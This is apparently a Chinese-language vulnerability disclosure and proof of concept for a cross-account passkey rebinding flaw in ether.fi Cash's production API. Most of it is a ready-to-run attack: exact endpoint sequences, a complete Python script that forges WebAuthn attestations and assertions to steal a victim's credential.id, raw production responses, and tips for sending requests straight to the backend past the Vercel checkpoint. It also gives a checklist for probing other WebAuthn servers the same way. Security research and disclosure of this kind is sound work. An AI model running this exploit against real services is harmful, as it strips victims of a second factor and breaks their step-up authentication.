# ether.fi Cash cash-api passkey credentialId 跨账号改绑（注册路径跨租户主键冲突）

## 0. 结论一句话

`POST /api/v2/auth/passkey/registration-response` 只按 `credential.id` 定位存储记录，**不校验该记录属主**。
任意已认证会话提交一个属于别人的 `credential.id` → 该记录被整体改绑到当前账号（公钥替换、`createdAt` 保留），
受害者账号的这条 passkey 立即消失，其 `authentication-options` 直接 500 `errors.auth.noPasskeysFound`。

影响：passkey 二因子被移除/降级（账号安全降级 + step-up 可用性 DoS），受害者 credentialId 被收编到攻击者账号。
**不是**完整会话接管：断言仍要求当前会话有效，且 `authentication-response` 不返回新 session cookie（`set-cookie: null`）。

## 1. 前置条件

1. 两个有效账号会话（本 PoC 用自建账号模拟“受害者 B / 攻击者 A”），请求头：
   ```
   Cookie: session_<uid>=<token>
   X-Active-User: <uid>
   X-Client-Platform: web
   ```
   建议同时带 `Origin: https://www.ether.fi`、`Referer: https://www.ether.fi/app/cash`。
2. 直连 `https://production.cash-api.aws.ether.fi`（**不要**打 `www.ether.fi`，那里有 Vercel Security Checkpoint，curl 会 429/挑战页）。
3. 知道受害者的 `credential.id`（base64url，无 padding）。该 ID 不是秘密：它由 RP 在认证挑战 `allowCredentials` 里回给客户端、也会出现在设备/前端日志。
4. 本地生成 P-256 密钥即可，**无需真实认证器**：`fmt:"none"` 的自签 attestation 被接受。

## 2. 复现步骤（判据在每步后）

| # | 动作 | 期望回显（阳性） |
|---|---|---|
| 0 | B 会话 `GET /api/v2/auth/user-credentials`，删掉 B 自己的旧凭据（`DELETE /api/v2/auth/passkey/{id}`），保证 B 只剩 0 条 | 200 `{"ok":true}` |
| 1 | B 会话 `POST /api/v2/auth/passkey/registration-options {}` 取 challenge → 用本地 P-256 构造 `fmt:"none"` attestation（`userHandle`=B uid）→ `POST /api/v2/auth/passkey/registration-response` | **201 `{"verified":true}`**；回读 B 凭据表 n=1，记下 `id` 与 `metadata.createdAt` |
| 2 | A 会话取**新的** challenge → 用**另一把**新私钥构造凭据，但把 `credential.id`/`rawId` 强制设为 B 的 id、`userHandle` 填 B 的 uid → `POST /api/v2/auth/passkey/registration-response` | **201 `{"verified":true}`**（这就是缺陷：没报冲突、没报 403/409） |
| 3 | 分别以 B、A 会话 `GET /api/v2/auth/user-credentials` | B: 200 n=**0**；A: 200 n=+1 且含该 id，其 `metadata.createdAt` **与步骤 1 完全一致**（=同一行 UPDATE，不是新建），`lastUsed` 已更新 |
| 4 | `POST /api/v2/auth/passkey/authentication-options`（B 与 A 各一次） | B: **500** `{"type":"PASSKEY - external library or api failure","externalErrorDetails":{"errorMessage":"errors.auth.noPasskeysFound"}}`；A: 201 且 `allowCredentials` 含该 id |
| 5 | A 用**自己的新私钥**对该 id 构造 assertion（`authenticatorData = sha256("ether.fi") ‖ 0x05 ‖ counter`，`clientDataJSON.type=webauthn.get`）→ `POST /api/v2/auth/passkey/authentication-response` | **201** `{"verified":true,"authenticationInfo":{"newCounter":8001,"credentialID":"<victim id>","userVerified":true,...}}`；`set-cookie: null` |
| 6 | **阴性对照**：B 会话 `DELETE /api/v2/auth/passkey/<A 的某凭据 id>` | **404** `{"message":"Passkey not found (error: 1218)"}` → 删除路径按属主隔离，证明缺陷只在注册路径 |

反向对照（加强结论）：B 会话注册 A 的 `3Hiim5RsoQ9KAFWLJ5dmPA` → 201，A 凭据 26→25，A 的 auth-options 不再含该 id。

## 3. 为什么判定成立（而不是“设计如此”）

- `createdAt` 原样保留 + 公钥可被新私钥断言 ⇒ 是同一行被 `UPDATE` 改 owner 与公钥，不是新增记录。
- 注册（无属主校验）与删除（跨账号 404）两种语义不一致 ⇒ 注册端点漏了归属检查。
- 受害者 `authentication-options` 从正常 201 变 500 `noPasskeysFound` ⇒ 受害者确实失去该因子（可观测的可用性影响）。

## 4. 失败时的常见原因

| 现象 | 原因 / 处理 |
|---|---|
| 401 `SESSION_INVALID` / 401 | `Cookie: session_<uid>` 的 uid 与 `X-Active-User` 不一致，或会话过期 |
| 400 校验失败（origin/rpId） | `clientDataJSON.origin` 必须是 `https://www.ether.fi`；attestation 里 rpIdHash 必须 `sha256("ether.fi")` |
| 400 challenge 不匹配 | challenge 一次性且短时效：`registration-options` 与 `registration-response` 必须紧邻，不要复用旧 challenge |
| 注册返回 409 / 400 “credential exists” | **服务端已修复**（加了唯一约束或属主校验），缺陷不可用 |
| B 凭据表没变、A 也没多 | id 没真正对上：必须是受害者的 base64url 原串（无 `=` padding），`rawId` 同步改 |
| 429 / 挑战页 HTML | 打到了 `www.ether.fi`；改直连 `production.cash-api.aws.ether.fi` |
| 拿到 201 但 B 的 auth-options 仍 201 | B 还有别的凭据，只删掉/改绑了一条；看 n 值与 `allowCredentials` 是否仍含目标 id |

## 5. 完整脚本（自包含，改 A/B 会话即可跑）

```python
#!/usr/bin/env python3
# ether.fi Cash passkey credentialId 跨账号改绑 PoC
# 依赖: pip install requests cryptography
import json, os, time, hashlib, struct, base64, requests
from cryptography.hazmat.primitives.asymmetric import ec
from cryptography.hazmat.primitives import hashes

BASE = "https://production.cash-api.aws.ether.fi"   # 直连，绕开 www 的 Vercel 挑战
RP_ID = "ether.fi"
ORIGIN = "https://www.ether.fi"

# 两个自建账号；A=攻击者会话，B=受害者会话（token 已脱敏，自行注册获取）
A = {"uid": "<A_UID>", "ck": "session_<A_UID>=<REDACTED>"}
B = {"uid": "<B_UID>", "ck": "session_<B_UID>=<REDACTED>"}

S = requests.Session(); S.trust_env = False

def req(method, path, d=None, body=None):
    h = {"User-Agent": "Mozilla/5.0", "Accept": "application/json",
         "Origin": ORIGIN, "Referer": ORIGIN + "/app/cash", "X-Client-Platform": "web"}
    if d:
        h["Cookie"] = d["ck"]; h["X-Active-User"] = d["uid"]
    if body is not None:
        h["Content-Type"] = "application/json"
    return S.request(method, BASE + path, headers=h,
                     data=json.dumps(body) if body is not None else None,
                     timeout=25, allow_redirects=False)

def b64u(b):
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()

# ---- 最小 CBOR 编码器（只覆盖本 PoC 需要的类型） ----
def cbor_head(major, n):
    if n < 24:   return bytes([(major << 5) | n])
    if n < 256:  return bytes([(major << 5) | 24, n])
    if n < 65536:return bytes([(major << 5) | 25]) + struct.pack(">H", n)
    return bytes([(major << 5) | 26]) + struct.pack(">I", n)

def cbor(o):
    if isinstance(o, int):   return cbor_head(0, o) if o >= 0 else cbor_head(1, -1 - o)
    if isinstance(o, bytes): return cbor_head(2, len(o)) + o
    if isinstance(o, str):   b = o.encode(); return cbor_head(3, len(b)) + b
    if isinstance(o, list):  return cbor_head(4, len(o)) + b"".join(cbor(x) for x in o)
    if isinstance(o, dict):  return cbor_head(5, len(o)) + b"".join(cbor(k) + cbor(v) for k, v in o.items())
    raise TypeError(type(o))

def make_cred(cid, challenge, user_handle):
    """cid 由调用方指定 —— 这正是被服务端信任的“全局主键”"""
    priv = ec.generate_private_key(ec.SECP256R1())
    pub = priv.public_key().public_numbers()
    cose = cbor({1: 2, 3: -7, -1: 1,
                 -2: pub.x.to_bytes(32, "big"), -3: pub.y.to_bytes(32, "big")})
    # flags=0x41 (UP|AT)，signCount=0，AAGUID 全 0
    auth_data = (hashlib.sha256(RP_ID.encode()).digest() + bytes([0x41]) +
                 struct.pack(">I", 0) + b"\x00" * 16 +
                 struct.pack(">H", len(cid)) + cid + cose)
    att = cbor({"fmt": "none", "attStmt": {}, "authData": auth_data})
    client = json.dumps({"type": "webauthn.create", "challenge": challenge,
                         "origin": ORIGIN, "crossOrigin": False},
                        separators=(",", ":")).encode()
    sid = b64u(cid)
    return priv, {"id": sid, "rawId": sid,
                  "response": {"clientDataJSON": b64u(client),
                               "attestationObject": b64u(att),
                               "transports": ["internal"],
                               "userHandle": user_handle},
                  "type": "public-key", "clientExtensionResults": {},
                  "authenticatorAttachment": "platform"}

def register(sess, cid, user_handle):
    r = req("POST", "/api/v2/auth/passkey/registration-options", d=sess)
    ch = r.json()["challenge"]
    priv, cred = make_cred(cid, ch, user_handle)
    rr = req("POST", "/api/v2/auth/passkey/registration-response", d=sess, body=cred)
    return priv, cred, rr

def assert_for(priv, cred_id, challenge, user_handle=None, sign_count=1):
    ad = hashlib.sha256(RP_ID.encode()).digest() + bytes([0x05]) + struct.pack(">I", sign_count)
    cd = json.dumps({"type": "webauthn.get", "challenge": challenge,
                     "origin": ORIGIN, "crossOrigin": False},
                    separators=(",", ":")).encode()
    sig = priv.sign(ad + hashlib.sha256(cd).digest(), ec.ECDSA(hashes.SHA256()))
    return {"id": cred_id, "rawId": cred_id,
            "response": {"authenticatorData": b64u(ad), "clientDataJSON": b64u(cd),
                         "signature": b64u(sig), "userHandle": user_handle},
            "type": "public-key", "clientExtensionResults": {}}

def creds(sess, tag):
    r = req("GET", "/api/v2/auth/user-credentials", d=sess)
    j = r.json(); arr = j if isinstance(j, list) else j.get("data", [])
    print(f"[{tag}] {r.status_code} n={len(arr)} ids={[c.get('id') for c in arr]}")
    return arr

print("== step0: 清空 B 自己的旧凭据（保证受害者只剩一条，便于判读）")
for c in creds(B, "B_before_clean"):
    print("  delete", c["id"], req("DELETE", f"/api/v2/auth/passkey/{c['id']}", d=B).status_code)

print("== step1: B 注册唯一 passkey（受害者凭据）")
CID_B = os.urandom(16)
priv_b, cred_b, r1 = register(B, CID_B, B["uid"])
print("  register", r1.status_code, r1.text[:200], "cred.id =", cred_b["id"])
b1 = creds(B, "B_after_register")
victim = b1[0] if b1 else None
print("  victim record:", json.dumps(victim, indent=1))

print("== step2: A 用 B 的 credential.id 注册（缺陷触发点）")
priv_a, cred_a, r2 = register(A, CID_B, B["uid"])   # 同一串 cid，新的私钥
print("  hijack register", r2.status_code, r2.text[:200])

print("== step3: 双向回读 —— 判据：B n->0，A 含该 id 且 createdAt 未变")
b2 = creds(B, "B_after_steal")
a2 = creds(A, "A_after_steal")
print("  victim_lost:", len(b2) == 0)
print("  attacker_record:", json.dumps([c for c in a2 if c.get("id") == cred_a["id"]], indent=1))

print("== step4: A 用新私钥对受害者 credentialId 断言")
r = req("POST", "/api/v2/auth/passkey/authentication-options", d=A)
j = r.json(); ch = j.get("challenge")
print("  A auth-options", r.status_code, "allow_n =", len(j.get("allowCredentials", [])))
if ch:
    ra = req("POST", "/api/v2/auth/passkey/authentication-response", d=A,
             body=assert_for(priv_a, cred_a["id"], ch, user_handle=B["uid"], sign_count=8001))
    print("  A assert", ra.status_code, ra.text[:300], "set-cookie:", ra.headers.get("set-cookie"))

print("== step5: 受害者 passkey step-up 已被打断（期望 500 noPasskeysFound）")
rb = req("POST", "/api/v2/auth/passkey/authentication-options", d=B)
print("  B auth-options", rb.status_code, rb.text[:300])

print("== step6: 阴性对照 —— 跨账号 DELETE 应 404（证明缺陷只在注册路径）")
if a2:
    rd = req("DELETE", f"/api/v2/auth/passkey/{a2[0]['id']}", d=B)
    print("  B delete A's cred:", rd.status_code, rd.text[:200])
```

## 6. 实测原始回显（脱敏，2026-11-10 生产）

```
[step1_B_register]   201 {"verified":true}  cred.id=cMSGDan5D-ldSrmyg9aGQg
                     B user-credentials: n=1, createdAt=2026-11-09T22:48:45.000Z
[step2_A_register_dup] 201 {"verified":true}  cred.id=cMSGDan5D-ldSrmyg9aGQg
[B_after_steal]      200 n=0 []
[A_after_steal]      200 n=26 ... {id:cMSGDan5D-ldSrmyg9aGQg,
                     createdAt:2026-11-09T22:48:45.000Z, lastUsed:2026-11-09T22:48:46.965Z}
[step4_A_assert_stolen] 201 {"verified":true,"authenticationInfo":{"newCounter":8001,
                     "credentialID":"cMSGDan5D-ldSrmyg9aGQg","userVerified":true,...}}
                     set-cookie: null
[B_authopts_after]   500 {"message":"Failed to generate authentication options",
                     "type":"PASSKEY - external library or api failure",
                     "externalErrorDetails":{"errorMessage":"errors.auth.noPasskeysFound"}}
[阴性对照] B DELETE /api/v2/auth/passkey/WmouCfx24z7vmTVHXdXamQ
                     404 {"message":"Passkey not found (error: 1218)"}
```

## 7. 通用化判据（换到别的 WebAuthn 服务端）

1. `registration-options` 由谁生成 `credential.id`？若服务端只发 challenge、ID 由客户端在响应里决定 → 立刻怀疑主键信任。
2. 用自己账号重复提交**同一个** `credential.id`：201 且列表不增加 = 覆盖写；400/409 = 有唯一约束。
3. 用**另一账号**的 `credential.id` 提交：201 且原账号少一条 = 跨租户改绑成立。
4. 补两条对照：同一 credentialId 的 `authentication-options` 前后归属变化 + 跨账号 DELETE 是否 404。
5. 定级时注意区分“因子移除/降级（medium）”与“会话接管（critical）”——本类缺陷单独不构成后者。
